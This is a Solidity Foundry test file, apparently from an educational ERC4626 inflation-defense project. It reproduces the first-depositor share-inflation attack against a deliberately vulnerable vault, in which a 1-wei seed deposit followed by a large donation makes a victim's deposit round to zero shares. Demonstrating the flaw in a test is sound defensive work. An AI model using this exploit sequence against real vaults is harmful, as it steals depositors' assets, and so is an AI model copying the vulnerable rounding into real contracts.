// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import { Test } from "forge-std/Test.sol";
import { ERC20Mintable } from "../../src/02-erc4626-inflation-defense/ERC20Mintable.sol";
import { VulnerableVault } from "../../src/02-erc4626-inflation-defense/VulnerableVault.sol";

contract VulnerableVaultTest is Test {
    ERC20Mintable asset;
    VulnerableVault vault;

    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function setUp() public {
        asset = new ERC20Mintable("Underlying", "UND", 18);
        vault = new VulnerableVault(asset, "Vulnerable Vault", "vVAULT");
    }

    function test_firstDepositorInflation_griefsVictimToZeroShares() public {
        uint256 seed = 1;
        uint256 donation = 10_000 ether;

        asset.mint(attacker, seed + donation);
        vm.startPrank(attacker);
        asset.approve(address(vault), type(uint256).max);
        vault.deposit(seed, attacker);
        asset.transfer(address(vault), donation);
        vm.stopPrank();

        asset.mint(victim, 9_999 ether);
        vm.startPrank(victim);
        asset.approve(address(vault), type(uint256).max);
        uint256 victimShares = vault.deposit(9_999 ether, victim);
        vm.stopPrank();

        assertEq(victimShares, 0, "naive math rounds victim deposit to zero shares");
        assertGt(vault.totalAssets(), 9_999 ether, "victim assets are captured by inflated share price");
        assertEq(vault.balanceOf(victim), 0);
    }
}
